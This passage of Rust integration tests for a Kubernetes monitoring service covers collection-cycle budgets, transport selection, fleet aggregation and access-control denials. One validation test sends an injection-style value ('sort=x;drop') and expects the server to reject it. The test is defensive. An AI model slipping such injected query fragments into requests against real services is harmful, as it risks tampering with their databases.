    let id = c["id"].as_str().unwrap();
    let mine = format!("--kubeconfig {} ", c["kubeconfig_path"].as_str().unwrap());
    let mut cfg = monitor_cfg(true, 60);
    cfg["namespaces"] = serde_json::json!(["bigfleet"]);
    cfg["exclusions"] = serde_json::json!([]);
    cfg["probes"] = serde_json::json!([]);
    let (st, _, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(cfg),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let spawns = || argv_log().iter().filter(|l| l.contains(&mine)).count();
    let status_rows = || {
        ctx.sink
            .inserts
            .lock()
            .unwrap()
            .iter()
            .filter(|(t, _)| t == "k8s_samples")
            .flat_map(|(_, nd)| nd.lines().map(str::to_string).collect::<Vec<_>>())
            .filter(|l| l.contains("\"metric\":\"restarts_total\""))
            .count()
    };
    let mut cycle_ms = Vec::new();
    for cycle in 0..2 {
        let before = spawns();
        let rows_before = status_rows();
        let t = std::time::Instant::now();
        let (st, body, text) = call(
            &ctx,
            &user,
            "POST",
            &format!("/k8s/clusters/{id}/monitor/run"),
            None,
        )
        .await;
        let wall = t.elapsed();
        assert_eq!(st, StatusCode::OK, "{text}");
        assert_eq!(body["pods_seen"], PODS as i64, "{body}");
        assert!(body["last_ok_at"].is_string(), "{body}");
        let n = spawns() - before;
        // One namespace: pods sweep + events + metrics-server + the gateway
        // attempt (+ its fallbacks) — independent of the pod count.
        assert!(
            n <= 2 + 4,
            "cycle {cycle}: {n} kubectl spawns for {PODS} pods"
        );
        // Run-now starts from fresh loop state, so each manual cycle is a
        // status heartbeat: every pod's status once — never more.
        assert_eq!(status_rows() - rows_before, PODS, "cycle {cycle}");
        cycle_ms.push(wall.as_millis());
    }
    eprintln!("2k-pod cycle wall ms: {cycle_ms:?}");
    // Budget (debug build, shared CI box): the release daemon is ~10x faster.
    // The best cycle: a stalled runner slows one cycle, a slow collector both.
    let best = cycle_ms.iter().min().unwrap();
    assert!(*best < 8_000, "2k-pod cycle took {best} ms: {cycle_ms:?}");
}

/// P1-001: histogram buckets feed the wide row's latency histogram only.
/// Written per series (one row per `le` per label set) they were ~84 % of
/// every raw row on a live install, re-folded by five views, read by nobody.
#[tokio::test]
async fn monitor_writes_histogram_buckets_only_into_the_wide_row() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let mut cfg = monitor_cfg(true, 60);
    cfg["probes"] = serde_json::json!([{
        "name": "prom", "port": 9000, "path": "/prom-metrics", "format": "prometheus"
    }]);
    let path = format!("/k8s/clusters/{id}/monitor");
    let (st, _, text) = call(&ctx, &user, "PUT", &path, Some(cfg)).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let (st, _, text) = call(&ctx, &user, "POST", &format!("{path}/run"), None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let inserts = ctx.sink.inserts.lock().unwrap().clone();
    let lines = |table: &str| -> Vec<String> {
        inserts
            .iter()
            .filter(|(t, _)| t == table)
            .flat_map(|(_, nd)| nd.lines().map(str::to_string).collect::<Vec<_>>())
            .collect()
    };
    let raw = lines("k8s_samples");
    assert!(
        raw.iter()
            .any(|l| l.contains("\"metric\":\"http_requests_total\"")),
        "{raw:#?}"
    );
    assert!(
        raw.iter()
            .any(|l| l.contains("\"metric\":\"http_request_duration_seconds_count\"")),
        "{raw:#?}"
    );
    assert!(!raw.iter().any(|l| l.contains("_bucket")), "{raw:#?}");
    let wide = lines("k8s_pod_cycle");
    assert!(
        wide.iter().any(|l| {
            let v: serde_json::Value = serde_json::from_str(l).unwrap();
            v["hist"].get("0.1").is_some() && v["hist"].get("+Inf").is_some()
        }),
        "{wide:#?}"
    );
}

/// Run one monitor cycle whose only probe hits `path`; returns the status
/// body and this cluster's argv lines from the run.
async fn monitor_cycle_with_probe(path: &str) -> (serde_json::Value, Vec<String>) {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let mine = format!("--kubeconfig {} ", c["kubeconfig_path"].as_str().unwrap());
    let mut cfg = monitor_cfg(true, 60);
    cfg["probes"] = serde_json::json!([{
        "name": "health", "port": 9000, "path": path, "format": "health"
    }]);
    let (st, _, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(cfg),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let (st, body, text) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/run"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let lines = argv_log()
        .into_iter()
        .filter(|l| l.contains(&mine))
        .collect();
    (body, lines)
}

fn count_lines(lines: &[String], needle: &str) -> usize {
    lines.iter().filter(|l| l.contains(needle)).count()
}

/// perf K1 — the live failure: the sample pod answered its APP's 404 through
/// the API-server proxy, the sniff read that as "proxy unavailable" and the
/// cycle spawned one `kubectl port-forward` per pod. An app 404 proves the
/// proxy works: proxy is chosen and ZERO port-forwards are spawned.
#[tokio::test]
async fn monitor_auto_transport_keeps_proxy_on_an_app_404() {
    let (body, lines) = monitor_cycle_with_probe("/app-404").await;
    assert_eq!(body["transport_used"], "proxy", "{body}");
    assert_eq!(count_lines(&lines, "port-forward"), 0, "{lines:#?}");
    // One sniff (decisive on the first pod) + one fetch per scraped pod.
    let targets =
        (body["pods_scraped"].as_i64().unwrap() + body["pods_failed"].as_i64().unwrap()) as usize;
    assert!(targets >= 2, "{body}");
    assert_eq!(
        count_lines(&lines, "/proxy/app-404"),
        1 + targets,
        "{lines:#?}"
    );
    // Spawn budget: the sweep (pods + events per namespace, metrics, the
    // gateway attempt) + the sniff + the per-pod fallback fetches — no
    // per-pod forwards on top.
    assert!(
        lines.len() <= 8 + targets,
        "{} spawns: {lines:#?}",
        lines.len()
    );
}

/// An API-server refusal (RBAC `Forbidden` on `pods/proxy`) is what selects
/// port-forward — decided on the first pod, no further sniffs.
#[tokio::test]
async fn monitor_auto_transport_uses_port_forward_when_the_api_server_denies_proxy() {
    let (body, lines) = monitor_cycle_with_probe("/api-denied").await;
    assert_eq!(body["transport_used"], "port_forward", "{body}");
    assert_eq!(count_lines(&lines, "/proxy/api-denied"), 1, "{lines:#?}");
}

/// Inconclusive answers (nothing listening on the port) try up to three pods
/// and stay on the cheap proxy path rather than forwarding every pod.
#[tokio::test]
async fn monitor_auto_transport_tries_several_pods_before_deciding() {
    let (body, lines) = monitor_cycle_with_probe("/not-listening").await;
    assert_eq!(body["transport_used"], "proxy", "{body}");
    assert_eq!(count_lines(&lines, "port-forward"), 0, "{lines:#?}");
    let targets =
        (body["pods_scraped"].as_i64().unwrap() + body["pods_failed"].as_i64().unwrap()) as usize;
    let sniffs = count_lines(&lines, "/proxy/not-listening") - targets;
    assert_eq!(sniffs, targets.min(3), "{lines:#?}");
}

#[tokio::test]
async fn monitor_test_probes_reports_per_probe_parse() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, _, _) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(false, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    let (st, body, text) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/test"),
        Some(serde_json::json!({})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["namespace"], "shop");
    assert_eq!(body["transport"], "proxy");
    assert_eq!(body["metrics_server"], "ok");
    let probes = body["probes"].as_array().unwrap();
    assert_eq!(probes.len(), 2);
    let info = probes.iter().find(|p| p["name"] == "info").unwrap();
    assert_eq!(info["ok"], true);
    assert_eq!(
        info["parse_errors"], 1,
        "mapping path missing in the `{{}}` body"
    );
    let health = probes.iter().find(|p| p["name"] == "health").unwrap();
    assert!(health["samples"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["metric"] == "up" && s["value"] == 1.0));

    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/test"),
        Some(serde_json::json!({"pod": "nope"})),
    )
    .await;
    assert_eq!(st, StatusCode::NOT_FOUND);
}

#[tokio::test]
async fn monitor_events_parse_detail_and_filter() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    ctx.sink.canned.lock().unwrap().push((
        "FROM k8s_events".into(),
        vec![serde_json::json!({
            "ts": "2026-09-05 08:00:00.000", "namespace": "shop", "workload": "frb", "pod": "frb-1", "container": "frb",
            "kind": "restart", "class": "oom", "reason": "OOMKilled", "exit_code": 137,
            "detail": "{\"planned_by\":\"\",\"prev_restarts\":0,\"next_restarts\":1}", "actor": ""
        })],
    ));
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/events?window=24h&class=oom"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body[0]["class"], "oom");
    assert_eq!(
        body[0]["detail"]["next_restarts"], 1,
        "detail JSON is parsed"
    );
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/events?class=bad%20class"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn fleet_routes_validate_and_aggregate_from_clickhouse_only() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap().to_string();
    // Identifier / allow-list validation happens before ClickHouse is consulted.
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/table?ns=a%20b",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/table?sort=detail",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/series?metric=cpu",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/events?sort=x;drop",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/filters?window=1y",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    // Canned ClickHouse answers, keyed by SQL substrings unique to each builder.
    {
        let mut canned = ctx.sink.canned.lock().unwrap();
        // The table's memory / rates / latency: ONE wide-tier totals read.
        canned.push((
            "AS last_mem, sum(req) AS req".into(),
            vec![serde_json::json!({
                "cluster_id": id, "namespace": "shop", "workload": "web",
                "n": 60, "pods": 2, "mem_n": 120, "mem_sum": 30000.0, "mem_max": 600.0,
                "last_mem_ts": 1_790_000_000, "last_mem": 600.0,
                "req": 1000.0, "err": 100.0, "lat_sum": 0.0, "lat_cnt": 0.0,
                "hist": {"0.1": 90.0, "+Inf": 100.0}
            })],
        ));
        canned.push((
            "UNION ALL".into(),
            vec![
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "n": 40}),
                serde_json::json!({"cluster_id": "gone", "namespace": "ops", "workload": "cron", "n": 2}),
            ],
        ));
        canned.push((
            "AS rank, tupleElement(max(v_last), 2) AS mem_last".into(),
            vec![
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-1", "metric": "mem_sys_bytes", "rank": 1, "mem_last": 900.0, "mem_avg": 800.0, "mem_max": 950.0}),
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-1", "metric": "mem_working_set_bytes", "rank": 0, "mem_last": 500.0, "mem_avg": 400.0, "mem_max": 600.0}),
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-2", "metric": "mem_working_set_bytes", "rank": 0, "mem_last": 100.0, "mem_avg": 100.0, "mem_max": 100.0}),
            ],
        ));
        canned.push((
            "kind IN ('restart', 'churn') AND ts >=".into(),
            vec![
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-1", "kind": "restart", "class": "oom", "n": 3}),
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-2", "kind": "churn", "class": "planned", "n": 2}),
                serde_json::json!({"cluster_id": "gone", "namespace": "ops", "workload": "cron", "pod": "cron-1", "kind": "restart", "class": "crash", "n": 1}),
            ],
        ));
        canned.push((
            "AS rps, sumIf(delta, startsWith(".into(),
            vec![serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "rps": 10.0, "err_rps": 1.0})],
        ));
        canned.push((
            "lb['le'] AS le".into(),
            vec![
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "le": "0.1", "delta": 90.0}),
                serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "le": "+Inf", "delta": 100.0}),
            ],
        ));
        canned.push((
            "class AS g".into(),
            vec![
                serde_json::json!({"g": "oom", "t": "2026-09-11T08:00:00Z", "v": 2}),
                serde_json::json!({"g": "oom", "t": "2026-09-11T09:00:00Z", "v": 1}),
                serde_json::json!({"g": "crash", "t": "2026-09-11T08:00:00Z", "v": 1}),
            ],
        ));
        canned.push((
            "SELECT count() AS n FROM k8s_events".into(),
            vec![serde_json::json!({"n": 7})],
        ));
        canned.push((
            "OFFSET".into(),
            vec![serde_json::json!({
                "ts": "2026-09-11T08:00:00Z", "cluster_id": id, "namespace": "shop", "workload": "web", "pod": "web-1", "container": "web",
                "kind": "restart", "class": "oom", "reason": "OOMKilled", "exit_code": 137, "detail": "{\"prev_restarts\":0}", "actor": ""
            })],
        ));
        canned.push((
            "lb['path'] AS path".into(),
            vec![serde_json::json!({"path": "/api/x", "method": "GET", "rps": 4.0, "err_rps": 1.0, "avg_ms": 12.5})],
        ));
    }

    // filters: registered cluster is named, an unregistered id survives under its id, rows are counted.
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/filters?window=6h",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let clusters = body["clusters"].as_array().unwrap();
    assert_eq!(clusters.len(), 2);
    let mine = clusters.iter().find(|c| c["id"] == id).unwrap();
    assert_eq!(mine["name"], c["name"]);
    assert_eq!(mine["rows"], 40);
    let gone = clusters.iter().find(|c| c["id"] == "gone").unwrap();
    assert_eq!(gone["name"], "gone");
    assert_eq!(body["workloads"].as_array().unwrap().len(), 2);
    assert!(
        body["pods"].as_array().unwrap().is_empty(),
        "pods are only listed for a narrowed selection"
    );

    // table: best memory gauge per pod, pods summed, restarts by class, err % and p95 derived.
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/table?window=1h&sort=restarts",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["total"], 2);
    let rows = body["rows"].as_array().unwrap();
    assert_eq!(rows[0]["workload"], "web", "most restarts first");
    assert_eq!(rows[0]["cluster"]["name"], c["name"]);
    assert_eq!(rows[0]["pods"], 2);
    assert_eq!(rows[0]["restarts"]["oom"], 3);
    assert_eq!(rows[0]["churn"], 2);
    assert_eq!(
        rows[0]["mem_last"], 600.0,
        "working-set wins over sys for web-1, plus web-2"
    );
    assert_eq!(rows[0]["mem_max"], 600.0);
    // rps / err_rps are totals over the window's seconds: compare the ratio
    // with a float tolerance.
    let err_pct = rows[0]["err_pct"].as_f64().unwrap();
    assert!((err_pct - 10.0).abs() < 1e-9, "{err_pct}");
    assert_eq!(rows[0]["latency_kind"], "p95");
    assert_eq!(
        rows[0]["latency_ms"], 100.0,
        "p95 lands in the +Inf bucket → previous bound"
    );
    assert_eq!(rows[1]["cluster_id"], "gone");
    assert_eq!(rows[1]["restarts"]["crash"], 1);
    // Ascending textual sort + paging.
    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/table?sort=workload&dir=asc&limit=1&offset=1",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["rows"].as_array().unwrap().len(), 1);
    assert_eq!(body["rows"][0]["workload"], "web");

    // series: restarts come back per class, labelled as the class.
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/series?metric=restarts&window=24h",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["by"], "class");
    assert_eq!(body["unit"], "count");
    let series = body["series"].as_array().unwrap();
    assert_eq!(series.len(), 2);
    assert_eq!(series[0]["key"], "crash");
    assert_eq!(series[1]["points"].as_array().unwrap().len(), 2);

    // events: detail parsed, cluster resolved, total from the count query.
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/events?window=24h&class=oom&sort=class&dir=asc",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["total"], 7);
    assert_eq!(body["sort"], "class");
    assert_eq!(body["rows"][0]["cluster"]["name"], c["name"]);
    assert_eq!(body["rows"][0]["detail"]["prev_restarts"], 0);

    // requests: rows plus which clusters keep request labels (none yet).
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/requests?window=1h",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["rows"][0]["path"], "/api/x");
    assert_eq!(body["rows"][0]["err_pct"], 25.0);
    assert_eq!(body["enabled_on"].as_array().unwrap().len(), 0);
    assert_eq!(body["disabled_on"][0]["id"], id);
    // Turning request_labels on round-trips through the config and shows up here.
    let mut cfg = monitor_cfg(false, 60);
    cfg["request_labels"] = serde_json::json!(true);
    let (st, body, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(cfg),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["config"]["request_labels"], true);
    let (_, body, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/monitor/fleet/requests?window=1h",
        None,
    )
    .await;
    assert_eq!(body["enabled_on"][0]["id"], id);
}

#[tokio::test]
async fn fleet_routes_need_clickhouse() {
    let (ctx, user) = TestCtx::with_sink(false).await;
    let (st, body, _) = call(&ctx, &user, "GET", "/k8s/monitor/fleet/table", None).await;
    assert_eq!(st, StatusCode::CONFLICT);
    assert_eq!(body["code"], "conflict");
}

#[tokio::test]
async fn monitor_health_digest_reports_disabled_then_stats() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/health"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["collector"]["enabled"], false);

    let (st, _, _) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(true, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/run"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    ctx.sink.canned.lock().unwrap().push((
        "argMax(last_value, last_ts) AS mem".into(),
        vec![serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web-5d4c-abcde", "pod": "web-5d4c-abcde", "mem": 900.0, "metric": "mem_sys_bytes"})],
    ));
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/health?window=1h"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["collector"]["enabled"], true);
    assert_eq!(body["pods"]["total"], 7);
    assert!(body["thresholds"]["mem_pct"].is_number());
    assert!(body["restarts"]["oom"].is_array());

    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/workloads?window=1h"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let wls = body["workloads"].as_array().unwrap();
    let web = wls
        .iter()
        .find(|w| w["workload"] == "web-5d4c-abcde")
        .expect("web workload from snapshot");
    assert_eq!(web["mem_bytes"], 900.0);
    assert!(web["spark"]["mem"].is_array());
}

#[tokio::test]
async fn new_clusters_are_private_and_guessed_namespace_reads_are_denied() {
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap();
    let mut outsider = owner.clone();
    outsider.id = otto_core::new_id();
    outsider.is_root = false;
    let (st, list, _) = call(&ctx, &outsider, "GET", "/k8s/clusters", None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(list, serde_json::json!([]), "ungranted cluster leaked");
    for suffix in [
        "",
        "/resources?kind=pods&ns=shop",
        "/metrics?ns=shop",
        "/pods/shop/web/logs",
    ] {
        let (st, _, _) = call(
            &ctx,
            &outsider,
            "GET",
            &format!("/k8s/clusters/{id}{suffix}"),
            None,
        )
        .await;
        assert_eq!(st, StatusCode::NOT_FOUND, "{suffix}");
    }
}

#[tokio::test]
async fn namespace_workloads_do_not_grant_secrets_metrics_exec_or_mutation() {
    use otto_core::access::{AccessActor, AccessRule, ResourceKind, RuleEffect, SubjectKind};
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let mut user = owner.clone();
    user.id = otto_core::new_id();
    user.is_root = false;
    sqlx::query("INSERT INTO users (id, username, password_hash, display_name, is_root, disabled, created_at) VALUES (?, 'limited', 'x', 'limited', 0, 0, ?)")
        .bind(&user.id).bind(Utc::now().to_rfc3339()).execute(&ctx.pool).await.unwrap();
    sqlx::query("INSERT INTO user_feature_grants (user_id, feature, capability) VALUES (?, 'kubernetes', 'view')")
        .bind(&user.id).execute(&ctx.pool).await.unwrap();
    let repo = otto_state::resource_access::ResourceAccessRepo::new(ctx.pool.clone());
    let mut policy = repo
        .get_policy(ResourceKind::K8sCluster, &id)
        .await
        .unwrap();
    for (operations, children) in [
        (vec!["discover"], None),
        (
            vec!["workloads_view", "resources_view", "logs"],
            Some(vec!["namespace:shop"]),
        ),
    ] {
        policy.rules.push(AccessRule {
            id: otto_core::new_id(),
            subject_kind: SubjectKind::User,
            subject_id: user.id.clone(),
            effect: RuleEffect::Allow,
            operations: operations.into_iter().map(str::to_string).collect(),
            children: children.map(|c| c.into_iter().map(str::to_string).collect()),
            credential_connection_id: None,
            grantable_operations: vec![],
        });
    }
    let actor = AccessActor {
        real_user_id: owner.id.clone(),
        effective_user_id: None,
    };
    repo.put_policy(&policy, policy.revision, &actor)
        .await
        .unwrap();
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=deployments&ns=shop"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    for suffix in [
        "/resources?kind=pods",
        "/resources?kind=pods&ns=other",
        "/resources?kind=secrets&ns=shop",
        "/resource?kind=secret&ns=shop&name=secret",
        "/metrics?ns=shop",
        "/pods/other/web/logs",
    ] {
        let (st, _, _) = call(
            &ctx,
            &user,
            "GET",
            &format!("/k8s/clusters/{id}{suffix}"),
            None,
        )
        .await;
        assert_eq!(st, StatusCode::FORBIDDEN, "{suffix}");
    }
    for (suffix, body) in [
        (
            "/exec",
            serde_json::json!({"workspace_id":"ws", "ns":"shop", "pod":"web"}),
        ),
        (
            "/k9s",
            serde_json::json!({"workspace_id":"ws", "ns":"shop"}),
        ),
        (
            "/actions",
            serde_json::json!({"action":"restart", "kind":"deployment", "ns":"shop", "name":"web"}),
        ),
    ] {
        let (st, _, _) = call(
            &ctx,
            &user,
            "POST",
            &format!("/k8s/clusters/{id}{suffix}"),
            Some(body),
        )
        .await;
        assert_eq!(st, StatusCode::FORBIDDEN, "{suffix}");
    }
    let (st, namespaces, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/namespaces"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(namespaces["namespaces"].as_array().unwrap().len(), 1);
    assert_eq!(namespaces["namespaces"][0]["name"], "shop");
    // A body held open across policy revocation must stop before releasing
    // another log chunk, even though the original HTTP request was allowed.
    use futures_util::StreamExt;
    let body = Body::from_stream(futures_util::stream::iter(vec![
        Ok::<_, std::io::Error>("first"),
        Ok("second"),
    ]));
    let mut stream = otto_k8s::access::guard_body(
        body,
        ctx.pool.clone(),
        user.clone(),
        id.clone(),
        "shop".into(),
    )
    .into_data_stream();
    assert_eq!(stream.next().await.unwrap().unwrap(), "first");
    let mut revoked = repo
        .get_policy(ResourceKind::K8sCluster, &id)
        .await
        .unwrap();
    revoked.rules.retain(|rule| rule.subject_id != user.id);
    repo.put_policy(&revoked, revoked.revision, &actor)
        .await
        .unwrap();
    // The guard rechecks at most once per GUARD_RECHECK (S6-08); past that
    // window the revoked grant must stop the next chunk.
    tokio::time::sleep(otto_connections::stream_guard::GUARD_RECHECK).await;
    assert!(
        stream.next().await.is_none(),
        "revoked logs still emitted a chunk"
    );
    assert!(
        ctx.recorder.last.lock().unwrap().is_none(),
        "denied session must never spawn"
    );
}

#[tokio::test]
async fn delegated_cluster_admin_cannot_attach_repoint_or_read_hidden_configuration() {
    use otto_core::access::{AccessActor, AccessRule, ResourceKind, RuleEffect, SubjectKind};
    let (ctx, root) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &root).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let mut user = root.clone();
    user.is_root = false;
    user.id = otto_core::new_id();
    sqlx::query("INSERT INTO users (id, username, password_hash, display_name, is_root, disabled, created_at) VALUES (?, 'delegated', 'x', 'delegated', 0, 0, ?)").bind(&user.id).bind(Utc::now().to_rfc3339()).execute(&ctx.pool).await.unwrap();
    sqlx::query("INSERT INTO user_feature_grants (user_id, feature, capability) VALUES (?, 'kubernetes', 'admin')").bind(&user.id).execute(&ctx.pool).await.unwrap();
    let repo = otto_state::resource_access::ResourceAccessRepo::new(ctx.pool.clone());
    let actor = AccessActor {
        real_user_id: root.id.clone(),
        effective_user_id: None,
    };
    let mut policy = repo
        .get_policy(ResourceKind::K8sCluster, &id)
        .await
        .unwrap();
    policy.rules.push(AccessRule {
        id: otto_core::new_id(),
        subject_kind: SubjectKind::User,
        subject_id: user.id.clone(),
        effect: RuleEffect::Allow,
        operations: vec![
            "discover".into(),
            "configure".into(),
            "workloads_view".into(),
            "exec".into(),
        ],
        children: None,
        credential_connection_id: None,
        grantable_operations: vec![],
    });
    repo.put_policy(&policy, policy.revision, &actor)
        .await
        .unwrap();
    for patch in [
        serde_json::json!({"context_name":"hidden-admin"}),
        serde_json::json!({"kubeconfig_path":"/tmp/hidden.yaml"}),
    ] {
        let (st, _, _) = call(
            &ctx,
            &user,
            "PATCH",
            &format!("/k8s/clusters/{id}"),
            Some(patch),
        )
        .await;
        assert_eq!(st, StatusCode::FORBIDDEN);
    }
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters",
        Some(serde_json::json!({"name":"alias", "context_name":"hidden-admin"})),
    )
    .await;
    assert_eq!(st, StatusCode::FORBIDDEN);
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name":"alias", "kubeconfig_yaml":"apiVersion: v1"})),
    )
    .await;
    assert_eq!(st, StatusCode::FORBIDDEN);
    let (st, renamed, _) = call(&ctx, &user, "PATCH", &format!("/k8s/clusters/{id}"), Some(serde_json::json!({"name":"renamed", "context_name":cluster["context_name"], "kubeconfig_path":cluster["kubeconfig_path"]}))).await;
    assert_eq!(st, StatusCode::OK, "{renamed}");
    let mut policy = repo
        .get_policy(ResourceKind::K8sCluster, &id)
        .await
        .unwrap();
    policy
        .rules
        .last_mut()
        .unwrap()
        .operations
        .retain(|op| op != "configure");
    repo.put_policy(&policy, policy.revision, &actor)
        .await
        .unwrap();
    for path in [format!("/k8s/clusters/{id}"), "/k8s/clusters".into()] {
        let (st, body, _) = call(&ctx, &user, "GET", &path, None).await;
        assert_eq!(st, StatusCode::OK);
        let body = if body.is_array() { &body[0] } else { &body };
        assert!(body["kubeconfig_path"].is_null());
        assert_eq!(body["context_name"], "");
        assert!(body["default_namespace"].is_null());
        assert_eq!(body["params"], serde_json::json!({}));
    }
    let (st, probe, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/test"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(probe["message"], "Connection succeeded");
    sqlx::query("DELETE FROM user_feature_grants WHERE user_id = ?")
        .bind(&user.id)
        .execute(&ctx.pool)
        .await
        .unwrap();
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/exec"),
        Some(serde_json::json!({"workspace_id":"w", "ns":"shop", "pod":"web"})),
    )
    .await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    assert!(ctx.recorder.last.lock().unwrap().is_none());
}

/// Seed a non-root Kubernetes:View user and add `rules` (operations,
/// children) for them to cluster `id`'s policy.
async fn limited_user(
    ctx: &TestCtx,
    owner: &User,
    id: &str,
    rules: Vec<(Vec<&str>, Option<Vec<&str>>)>,
) -> User {
    use otto_core::access::{AccessActor, AccessRule, ResourceKind, RuleEffect, SubjectKind};
    let mut user = owner.clone();
